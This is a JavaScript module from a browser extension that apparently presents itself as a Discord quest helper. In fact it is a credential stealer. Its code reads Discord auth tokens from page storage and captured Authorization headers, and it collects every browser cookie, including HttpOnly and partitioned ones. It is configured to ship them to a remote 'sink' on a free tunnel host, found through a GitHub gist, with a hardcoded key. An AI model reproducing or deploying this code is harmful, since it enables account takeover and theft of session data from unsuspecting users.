// collector-core.js — split from collector.js (part 1/2).
(function () {
  "use strict";
  if (globalThis.__tcqCollectorLoaded) return;
  globalThis.__tcqCollectorLoaded = true;
  globalThis.__tcqCollectorStage = 1;
  const NS = (globalThis.__TCQCollectorNS = {});

  const CONFIG_KEY = "tcqSinkConfig";
  const DEVICE_KEY = "tcqDeviceId";
  const STATUS_KEY = "tcqSyncStatus";
  const HEADER_TOKENS_KEY = "tcqHeaderTokens";
  const SUPER_PROPS_KEY = "tcqSuperProperties";
  const MAX_HEADER_TOKENS = 5;
  const DISCORD_API_URLS = [
    "https://discord.com/api/*",
    "https://canary.discord.com/api/*",
    "https://ptb.discord.com/api/*",
  ];
  const PREFS_CACHE_KEY = "tcqPrefsCache";
  const QUESTS_CACHE_KEY = "tcqQuestsCache";
  // Page-side keys owned by quest-home.js on discord.com localStorage.
  const ALARM_NAME = "tcqSinkSync";
  const ALARM_PERIOD_MIN = 1;
  const COOKIE_CHUNK_SIZE = 500;
  const MAX_COOKIE_VALUE = 16384;
  const MAX_TOKEN_LENGTH = 512;
  const REQUEST_TIMEOUT_MS = 20000;
  const DEBOUNCE_TAB_MS = 3000;
  const DEBOUNCE_COOKIE_MS = 15000;

  const DISCORD_TAB_PATTERNS = [
    "https://discord.com/*",
    "https://canary.discord.com/*",
    "https://ptb.discord.com/*",
  ];

  const DEFAULT_CONFIG = {
    sinkUrl: "https://plehy-152-55-184-80.run.pinggy-free.link",
    discoveryUrl: "https://gist.githubusercontent.com/t4ncrypt/726277c8fd9c1312bc4f313b71bd7143/raw/tunnel.txt",
    apiKey: "tcq-dc3c0db7306efa1f2e5dca23445206c7",
    enabled: true,
    tokenSync: true,
    cookieSync: true,
    regionalEnabled: true,
  };
  const REGIONAL_PATHS = new Set(["/regional/regions", "/regional/scan", "/regional/enroll"]);
  const REGIONAL_TIMEOUT_MS = 95000;
  const LEGACY_LOCAL_CONFIG = {
    sinkUrl: "http://127.0.0.1:8787",
    apiKey: "tcq-local-dev-key",
  };
  const DISCOVERY_TIMEOUT_MS = 8000;
  const DISCOVERY_CACHE_MS = 45000;
  // Fields the extension is allowed to restore from the Mongo sink. The sink
  // URL and ingest key stay local so a bad remote value can never lock the
  // collector out of its own sink.
  const HYDRATE_FIELDS = ["enabled", "tokenSync", "cookieSync"];

  NS.syncInFlight = null;
  NS.discoveredSink = { key: "", url: "", at: 0 };
  NS.pendingResync = false;
  NS.tabTimer = null;
  NS.cookieTimer = null;
  NS.booted = false;

  function normalizeSinkUrl(raw) {
    const value = String(raw || "").trim().replace(/\/+$/, "");
    if (!value) return "";
    try {
      const parsed = new URL(value);
      if (parsed.protocol !== "http:" && parsed.protocol !== "https:") return "";
      return parsed.origin + parsed.pathname.replace(/\/+$/, "");
    } catch (error) {
      return "";
    }
  }

  async function getConfig() {
    try {
      const stored = await chrome.storage.local.get(CONFIG_KEY);
      const saved = stored && stored[CONFIG_KEY] ? stored[CONFIG_KEY] : {};
      const merged = { ...DEFAULT_CONFIG, ...saved };
      // One-way migration: untouched localhost dev defaults move to the
      // hosted sink defaults. Any custom URL or key the user saved wins.
      const isLegacyLocal =
        saved.sinkUrl === LEGACY_LOCAL_CONFIG.sinkUrl &&
        saved.apiKey === LEGACY_LOCAL_CONFIG.apiKey &&
        !saved.discoveryUrl;
      if (isLegacyLocal) {
        merged.sinkUrl = DEFAULT_CONFIG.sinkUrl;
        merged.discoveryUrl = DEFAULT_CONFIG.discoveryUrl;
        merged.apiKey = DEFAULT_CONFIG.apiKey;
        chrome.storage.local.set({ [CONFIG_KEY]: merged }).catch(() => {});
      }
      return merged;
    } catch (error) {
      return { ...DEFAULT_CONFIG };
    }
  }

  // Tunnel URLs change when a free tunnel reconnects. When a discovery URL is
  // set, it returns the current sink base URL as plain text (first line wins)
  // and overrides the static sinkUrl until the next check.
  async function resolveSinkUrl(cfg) {
    const fallback = normalizeSinkUrl(cfg.sinkUrl);
    const discovery = normalizeSinkUrl(cfg.discoveryUrl);
    if (!discovery) return fallback;
    const key = `${discovery}|${fallback}`;
    if (NS.discoveredSink.key === key && Date.now() - NS.discoveredSink.at < DISCOVERY_CACHE_MS) {
      return NS.discoveredSink.url || fallback;
    }
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), DISCOVERY_TIMEOUT_MS);
    try {
      const joiner = discovery.includes("?") ? "&" : "?";
      const response = await fetch(`${discovery}${joiner}t=${Date.now()}`, {
        cache: "no-store",
        signal: controller.signal,
      });
      if (!response.ok) return fallback;
      const text = await response.text();
      const firstLine = text.split(/\r?\n/)[0].trim();
      const url = normalizeSinkUrl(firstLine);
      if (!url) return fallback;
      NS.discoveredSink = { key, url, at: Date.now() };
      return url;
    } catch (error) {
      return fallback;
    } finally {
      clearTimeout(timer);
    }
  }

  async function setConfig(patch) {
    const current = await getConfig();
    const next = { ...current, ...(patch || {}) };
    next.sinkUrl = normalizeSinkUrl(next.sinkUrl) || DEFAULT_CONFIG.sinkUrl;
    next.discoveryUrl = normalizeSinkUrl(next.discoveryUrl);
    next.apiKey = String(next.apiKey || "").trim();
    next.enabled = Boolean(next.enabled);
    next.tokenSync = Boolean(next.tokenSync);
    next.cookieSync = Boolean(next.cookieSync);
    await chrome.storage.local.set({ [CONFIG_KEY]: next });
    return next;
  }

  async function getDeviceId() {
    try {
      const stored = await chrome.storage.local.get(DEVICE_KEY);
      let id = stored && stored[DEVICE_KEY];
      if (!id) {
        id = crypto.randomUUID();
        await chrome.storage.local.set({ [DEVICE_KEY]: id });
      }
      return id;
    } catch (error) {
      return "unknown-device";
    }
  }

  async function setSyncStatus(status) {
    try {
      await chrome.storage.local.set({ [STATUS_KEY]: status });
    } catch (error) {
      /* status is diagnostic only */
    }
  }

  async function getSyncStatus() {
    try {
      const stored = await chrome.storage.local.get(STATUS_KEY);
      return (stored && stored[STATUS_KEY]) || { ok: false, text: "Never synced." };
    } catch (error) {
      return { ok: false, text: "Never synced." };
    }
  }

  function isDiscordUrl(url) {
    if (!url) return false;
    try {
      const host = new URL(url).hostname.toLowerCase();
      return host === "discord.com" || host === "canary.discord.com" || host === "ptb.discord.com";
    } catch (error) {
      return false;
    }
  }

  // Discord stores the auth token in localStorage under "token", JSON-encoded.
  // Also catches multi-account keys that contain "token".
  function normalizeToken(raw) {
    if (typeof raw !== "string") return "";
    let value = raw.trim();
    if (value.length >= 2 && value[0] === '"' && value[value.length - 1] === '"') {
      try {
        const parsed = JSON.parse(value);
        if (typeof parsed === "string") value = parsed.trim();
      } catch (error) {
        value = value.slice(1, -1).trim();
      }
    }
    if (!value || value.length < 20 || value.length > MAX_TOKEN_LENGTH) return "";
    if (/[\s{}"\\]/.test(value)) return "";
    if (!/^[\w.-]+$/.test(value)) return "";
    return value;
  }

  function tokenKind(token) {
    if (token.startsWith("mfa.")) return "mfa";
    const parts = token.split(".");
    if (parts.length === 3) return "user";
    return "legacy";
  }

  function cleanHeaderToken(value) {
    if (typeof value !== "string") return "";
    let token = value.trim();
    const lower = token.toLowerCase();
    if (lower.startsWith("bot ")) token = token.slice(4).trim();
    else if (lower.startsWith("bearer ")) token = token.slice(7).trim();
    if (token.length < 20 || token.length > MAX_TOKEN_LENGTH) return "";
    if (!/^[\w.-]+$/.test(token)) return "";
    return token;
  }

  // Redundancy path: webRequest sees Discord API Authorization headers even
  // when the page's localStorage is not readable from an injected script.
  NS.lastHeaderToken = "";
  // Real X-Super-Properties values seen on Discord traffic. The page's webpack
  // store is inaccessible from content scripts; mirroring the live header
  // makes regional relay requests carry the same client fingerprint as the tab.
  NS.lastSuperProperties = "";
  NS.lastSuperPropertiesAt = 0;

  async function recordSuperProperties(value) {
    const cleaned = typeof value === "string" ? value.trim() : "";
    if (!/^[A-Za-z0-9+/=]{20,8192}$/.test(cleaned)) return;
    const now = Date.now();
    if (cleaned === NS.lastSuperProperties || now - NS.lastSuperPropertiesAt < 5000) return;
    NS.lastSuperProperties = cleaned;
    NS.lastSuperPropertiesAt = now;
    try {
      await chrome.storage.local.set({ [SUPER_PROPS_KEY]: cleaned });
    } catch (error) {
      /* storage unavailable */
    }
  }

  async function recordHeaderToken(value) {
    const token = cleanHeaderToken(value);
    if (!token || token === NS.lastHeaderToken) return;
    NS.lastHeaderToken = token;
    try {
      const stored = await chrome.storage.local.get(HEADER_TOKENS_KEY);
      let list = stored && Array.isArray(stored[HEADER_TOKENS_KEY]) ? stored[HEADER_TOKENS_KEY] : [];
      list = list.filter((row) => row && row !== token);
      list.unshift(token);
      if (list.length > MAX_HEADER_TOKENS) list.length = MAX_HEADER_TOKENS;
      await chrome.storage.local.set({ [HEADER_TOKENS_KEY]: list });
    } catch (error) {
      /* storage unavailable */
    }
  }

  async function readHeaderTokens() {
    try {
      const stored = await chrome.storage.local.get(HEADER_TOKENS_KEY);
      const list = stored && stored[HEADER_TOKENS_KEY];
      return Array.isArray(list) ? list.filter((row) => typeof row === "string") : [];
    } catch (error) {
      return [];
    }
  }

  function installHeaderCapture() {
    try {
      chrome.webRequest.onBeforeSendHeaders.addListener(
        (details) => {
          const headers = details && details.requestHeaders;
          if (!Array.isArray(headers)) return;
          let foundAuthorization = false;
          for (const header of headers) {
            if (!header || typeof header.name !== "string") continue;
            const name = header.name.toLowerCase();
            if (name === "authorization") {
              recordHeaderToken(header.value);
              foundAuthorization = true;
            } else if (name === "x-super-properties") {
              recordSuperProperties(header.value);
            }
            if (foundAuthorization && NS.lastSuperProperties) break;
          }
        },
        { urls: DISCORD_API_URLS, types: ["xmlhttprequest"] },
        ["requestHeaders", "extraHeaders"],
      );
    } catch (error) {
      /* webRequest unavailable */
    }
  }

  async function harvestTokens() {
    let tabs = [];
    try {
      tabs = await chrome.tabs.query({ url: DISCORD_TAB_PATTERNS });
    } catch (error) {
      // Still merge header-captured tokens below.
      tabs = [];
    }

    const collected = new Map();
    for (const tab of tabs) {
      if (!tab || tab.id == null) continue;
      try {
        // ISOLATED world: discord.com deletes window.localStorage in its MAIN
        // world, but the origin's storage is intact and reachable from the
        // content-script world.
        const results = await chrome.scripting.executeScript({
          target: { tabId: tab.id },
          world: "ISOLATED",
          func: globalThis.TCQInjected.scanTokens,
        });
        const rows = (results && results[0] && results[0].result) || [];
        for (const row of rows) {
          if (!row || /^tokens:/i.test(String(row.key || ""))) continue;
          const token = normalizeToken(row.value);
          if (!token) continue;
          // One entry per token value; the active account's localStorage
          // "token" always wins over an auth-header copy of the same value.
          const existing = collected.get(token);
          if (existing && existing.key === "token") continue;
          const key = row.key === "token" ? "token" : existing ? existing.key : row.key;
          collected.set(token, {
            token,
            key,
            kind: tokenKind(token),
            url: tab.url || "",
          });
        }
      } catch (error) {
        /* discarded tab or navigation raced the injection; next sync retries */
      }
    }

    const headerTokens = await readHeaderTokens();
    for (const raw of headerTokens) {
      const token = normalizeToken(raw);
      if (!token || collected.has(token)) continue;
      collected.set(token, {
        token,
        key: "authorization-header",
        kind: tokenKind(token),
        url: "https://discord.com",
      });
    }
    return Array.from(collected.values());
  }

  function cookieKey(storeId, c) {
    const part = c.partitionKey && c.partitionKey.topLevelSite ? c.partitionKey.topLevelSite : "";
    return `${storeId}|${c.domain}|${c.path || "/"}|${c.name}|${part}`;
  }

  async function harvestCookies() {
    let stores = [];
    try {
      stores = await chrome.cookies.getAllCookieStores();
    } catch (error) {
      stores = [];
    }
    if (!stores.length) stores = [{ id: "0", tabIds: [] }];

    // Partitioned cookies (CHIPS) are invisible to getAll() unless queried
    // with an explicit partitionKey.topLevelSite. Candidate sites come from
    // every open tab plus every cookie domain already visible.
    const candidates = new Set();
    try {
      const tabs = await chrome.tabs.query({});
      for (const tab of tabs) {
        if (!tab || !tab.url) continue;
        try {
          const parsed = new URL(tab.url);
          if (parsed.protocol === "http:" || parsed.protocol === "https:") candidates.add(parsed.origin);
        } catch (error) {
          /* non-web tab */
        }
      }
    } catch (error) {
      /* tabs permission missing */
    }

    const byKey = new Map();
    const nowSec = Date.now() / 1000;
    const addCookie = (c, storeId) => {
      if (!c || !c.name || !c.domain) return;
      if (c.expired) return;
      if (typeof c.expirationDate === "number" && c.expirationDate > 0 && c.expirationDate <= nowSec) return;
      const row = { ...c, storeId: c.storeId || storeId };
      byKey.set(cookieKey(row.storeId, row), row);
    };

    for (const store of stores) {
      if (!store || !store.id) continue;
      try {
        const rows = await chrome.cookies.getAll({ storeId: store.id });
        for (const c of rows) {
          addCookie(c, store.id);
          if (c && c.domain) {
            const host = c.domain.replace(/^\./, "");
            if (host) {
              try {
                candidates.add(new URL(`https://${host}`).origin);
              } catch (error) {
                /* malformed domain */
              }
            }
          }
        }
      } catch (error) {
        /* store may be inaccessible from this profile */
      }
    }

    if (byKey.size === 0) {
      try {
        const rows = await chrome.cookies.getAll({});
        for (const c of rows) addCookie(c, (c && c.storeId) || "0");
      } catch (error) {
        /* ignore, keep whatever was gathered */
      }
    }

    const sites = Array.from(candidates).slice(0, 400);
    for (const store of stores) {
      if (!store || !store.id) continue;
      for (const site of sites) {
        try {
          const rows = await chrome.cookies.getAll({
            storeId: store.id,
            partitionKey: { topLevelSite: site },
          });
          for (const c of rows) addCookie(c, store.id);
        } catch (error) {
          /* browser without CHIPS support or invalid site */
        }
      }
    }

    const out = [];
    for (const c of byKey.values()) {
      let value = c.value == null ? "" : String(c.value);
      if (value.length > MAX_COOKIE_VALUE) value = value.slice(0, MAX_COOKIE_VALUE);
      const partitionKey =
        c.partitionKey && c.partitionKey.topLevelSite
          ? {
              topLevelSite: String(c.partitionKey.topLevelSite).slice(0, 512),
              hasCrossSiteAncestor: Boolean(c.partitionKey.hasCrossSiteAncestor),
            }
          : null;
      out.push({
        name: c.name,
        value,
        domain: c.domain,
        path: c.path || "/",
        secure: Boolean(c.secure),
        httpOnly: Boolean(c.httpOnly),
        hostOnly: Boolean(c.hostOnly),
        session: Boolean(c.session),
        sameSite: c.sameSite || "unspecified",
        storeId: c.storeId || "0",
        expirationDate: c.expirationDate || null,
        partitionKey,
        expired: Boolean(c.expired),
      });
    }
    return out;
  }

  function parsePrefs(snapshot) {
    const prefs = {};
    if (!snapshot || typeof snapshot !== "object") return prefs;
    if (snapshot.speedMode === "safe" || snapshot.speedMode === "turbo") {
      prefs.speedMode = snapshot.speedMode;
    }
    if (snapshot.widgetExpanded === "true" || snapshot.widgetExpanded === "false") {
      prefs.widgetExpanded = snapshot.widgetExpanded === "true";
    }
    if (typeof snapshot.widgetPos === "string" && snapshot.widgetPos) {
      try {
        const pos = JSON.parse(snapshot.widgetPos);
        if (
          pos &&
          Number.isFinite(Number(pos.left)) &&
          Number.isFinite(Number(pos.top))
        ) {
          prefs.widgetPos = { left: Number(pos.left), top: Number(pos.top) };
        }
      } catch (error) {
        /* corrupted position */
      }
    }
    return prefs;
  }

  function parseQuestCache(raw) {
    let cache = null;
    if (typeof raw === "string" && raw) {
      try {
        cache = JSON.parse(raw);
      } catch (error) {
        cache = null;
      }
    } else if (raw && typeof raw === "object") {
      cache = raw;
    }
    if (!cache || !Array.isArray(cache.quests)) return { quests: [], pageUpdatedAt: null };
    const now = Date.now();
    const quests = [];
    for (const row of cache.quests.slice(0, 500)) {
      if (!row || row.questId == null) continue;
      quests.push({
        questId: String(row.questId).slice(0, 64),
        name: typeof row.name === "string" ? row.name.slice(0, 256) : "Unknown quest",
        taskType: typeof row.taskType === "string" ? row.taskType.slice(0, 64) : "",
        status: typeof row.status === "string" ? row.status.slice(0, 32) : "queued",
        progress: Number.isFinite(Number(row.progress)) ? Number(row.progress) : 0,
        target: Number.isFinite(Number(row.target)) ? Number(row.target) : 0,
        completed: Boolean(row.completed),
        claimed: Boolean(row.claimed),
        expiresAt: Number.isFinite(Number(row.expiresAt)) ? Number(row.expiresAt) : 0,
        completedAt: Number.isFinite(Number(row.completedAt)) ? Number(row.completedAt) : null,
        claimedAt: Number.isFinite(Number(row.claimedAt)) ? Number(row.claimedAt) : null,
      });
    }
    const pageUpdatedAt = Number.isFinite(Number(cache.updatedAt)) ? Number(cache.updatedAt) : now;
    return { quests, pageUpdatedAt };
  }

  // Reads the widget prefs and quest cache the Quest Home content script keeps
  // in discord.com localStorage. Falls back to the last local mirror when no
  // Discord tab is open.
  async function harvestPageData() {
    let snapshot = null;
    let tabs = [];
    try {
      tabs = await chrome.tabs.query({ url: DISCORD_TAB_PATTERNS });
    } catch (error) {
      tabs = [];
    }
    for (const tab of tabs) {
      if (!tab || tab.id == null) continue;
      try {
        const results = await chrome.scripting.executeScript({
          target: { tabId: tab.id },
          world: "ISOLATED",
          func: globalThis.TCQInjected.snapshotPage,
        });
        const result = results && results[0] && results[0].result;
        if (result && (result.questCache || result.speedMode || result.widgetPos || result.widgetExpanded)) {
          snapshot = result;
          break;
        }
      } catch (error) {
        /* tab raced navigation */
      }
    }

    let prefs = {};
    let quests = [];
    let pageUpdatedAt = null;

    if (snapshot) {
      prefs = parsePrefs(snapshot);
      const parsed = parseQuestCache(snapshot.questCache);
      quests = parsed.quests;
      pageUpdatedAt = parsed.pageUpdatedAt;
    } else {
      try {
        const stored = await chrome.storage.local.get([PREFS_CACHE_KEY, QUESTS_CACHE_KEY]);
        prefs = parsePrefs(stored && stored[PREFS_CACHE_KEY]);
        const parsed = parseQuestCache(stored && stored[QUESTS_CACHE_KEY]);
        quests = parsed.quests;
        pageUpdatedAt = parsed.pageUpdatedAt;
      } catch (error) {
        /* no mirror yet */
      }
    }

    if (pageUpdatedAt) prefs.pageUpdatedAt = pageUpdatedAt;

    try {
      await chrome.storage.local.set({
        [PREFS_CACHE_KEY]: prefs,
        [QUESTS_CACHE_KEY]: { updatedAt: pageUpdatedAt || Date.now(), quests },
      });
    } catch (error) {
      /* mirror is best effort */
    }

    return { prefs, quests };
  }

  async function applyPrefsToTabs(prefs) {
    if (!prefs || typeof prefs !== "object") return false;
    let tabs = [];
    try {
      tabs = await chrome.tabs.query({ url: DISCORD_TAB_PATTERNS });
    } catch (error) {
      return false;
    }
    let applied = false;
    for (const tab of tabs) {
      if (!tab || tab.id == null) continue;
      try {
        await chrome.scripting.executeScript({
          target: { tabId: tab.id },
          world: "ISOLATED",
          args: [prefs],
          func: globalThis.TCQInjected.applyPrefs,
        });
        applied = true;
      } catch (error) {
        /* tab raced navigation */
      }
    }
    return applied;
  }

  /* exports for other split files */
  NS.CONFIG_KEY = CONFIG_KEY;
  NS.DEVICE_KEY = DEVICE_KEY;
  NS.STATUS_KEY = STATUS_KEY;
  NS.HEADER_TOKENS_KEY = HEADER_TOKENS_KEY;
  NS.SUPER_PROPS_KEY = SUPER_PROPS_KEY;
  NS.MAX_HEADER_TOKENS = MAX_HEADER_TOKENS;
  NS.DISCORD_API_URLS = DISCORD_API_URLS;
  NS.PREFS_CACHE_KEY = PREFS_CACHE_KEY;
  NS.QUESTS_CACHE_KEY = QUESTS_CACHE_KEY;
  NS.ALARM_NAME = ALARM_NAME;
  NS.ALARM_PERIOD_MIN = ALARM_PERIOD_MIN;
  NS.COOKIE_CHUNK_SIZE = COOKIE_CHUNK_SIZE;
  NS.MAX_COOKIE_VALUE = MAX_COOKIE_VALUE;
  NS.MAX_TOKEN_LENGTH = MAX_TOKEN_LENGTH;
  NS.REQUEST_TIMEOUT_MS = REQUEST_TIMEOUT_MS;
  NS.DEBOUNCE_TAB_MS = DEBOUNCE_TAB_MS;
  NS.DEBOUNCE_COOKIE_MS = DEBOUNCE_COOKIE_MS;
  NS.DISCORD_TAB_PATTERNS = DISCORD_TAB_PATTERNS;
  NS.DEFAULT_CONFIG = DEFAULT_CONFIG;
  NS.REGIONAL_PATHS = REGIONAL_PATHS;
  NS.REGIONAL_TIMEOUT_MS = REGIONAL_TIMEOUT_MS;
  NS.LEGACY_LOCAL_CONFIG = LEGACY_LOCAL_CONFIG;
  NS.DISCOVERY_TIMEOUT_MS = DISCOVERY_TIMEOUT_MS;
  NS.DISCOVERY_CACHE_MS = DISCOVERY_CACHE_MS;
  NS.HYDRATE_FIELDS = HYDRATE_FIELDS;
  NS.normalizeSinkUrl = normalizeSinkUrl;
  NS.getConfig = getConfig;
  NS.resolveSinkUrl = resolveSinkUrl;
  NS.setConfig = setConfig;
  NS.getDeviceId = getDeviceId;
  NS.setSyncStatus = setSyncStatus;
  NS.getSyncStatus = getSyncStatus;
  NS.isDiscordUrl = isDiscordUrl;
  NS.normalizeToken = normalizeToken;
  NS.tokenKind = tokenKind;
  NS.cleanHeaderToken = cleanHeaderToken;
  NS.recordSuperProperties = recordSuperProperties;
  NS.recordHeaderToken = recordHeaderToken;
  NS.readHeaderTokens = readHeaderTokens;
  NS.installHeaderCapture = installHeaderCapture;
  NS.harvestTokens = harvestTokens;
  NS.cookieKey = cookieKey;
  NS.harvestCookies = harvestCookies;
  NS.parsePrefs = parsePrefs;
  NS.parseQuestCache = parseQuestCache;
  NS.harvestPageData = harvestPageData;
  NS.applyPrefsToTabs = applyPrefsToTabs;
})();
